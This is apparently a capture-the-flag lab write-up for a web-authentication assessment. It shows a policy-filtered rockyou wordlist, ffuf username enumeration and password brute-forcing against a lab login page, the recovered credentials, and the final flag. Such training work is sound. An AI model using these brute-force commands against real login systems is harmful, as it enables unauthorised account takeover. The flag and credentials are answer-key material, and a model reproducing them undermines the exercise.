---
icon: key
noIndex: true
---


# Skills assessment

## Skills Assessment

### Scenario

The tech company `SecureMint Innovations` has tasked you to perform a security assessment of their web application after deploying an entirely new authentication concept, including an updated password policy designed to strengthen overall account security. The client wants assurance that no hidden weaknesses could still put user accounts at risk. Your task is to focus specifically on identifying vulnerabilities within the authentication process. Try to utilize the various techniques you learned in this module to identify and exploit vulnerabilities found in the web application.

<details>

<summary>Combine the attacks you have learned in this module to obtain the flag.</summary>

{% code overflow="wrap" %}
```bash
grep -E '^[A-Za-z0-9]{12}$' /usr/share/wordlists/rockyou.txt | grep '[a-z]' | grep '[A-Z]' | grep '[0-9]' > rockyou_policy.txt
```
{% endcode %}

{% code overflow="wrap" %}
```python
ffuf -w /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt \
-u "http://154.57.164.81:31665/login.php" \
-X POST \
-H "Content-Type: application/x-www-form-urlencoded" \
-b "PHPSESSID=4o61p4spv0v0gkt0nl9v6abe8r" \
-d "username=FUZZ&password=Abcdef123456&submit=submit" \
-mr "Invalid credentials" \
-t 50
```
{% endcode %}

* gladys

{% code overflow="wrap" %}
```bash
ffuf -w rockyou_policy.txt -u "http://154.57.164.81:31665/login.php" \
-X POST \
-H "Content-Type: application/x-www-form-urlencoded" \
-b "PHPSESSID=4o61p4spv0v0gkt0nl9v6abe8r" \
-d "username=gladys&password=FUZZ&submit=submit" \
-fr "Invalid credentials" \
-t 50
```
{% endcode %}

* dWinaldasD13

{% code overflow="wrap" %}
```bash
GET /profile.php HTTP/1.1
```
{% endcode %}

* HTB{d86115e037388d0fa29280b737fd9171}

</details>
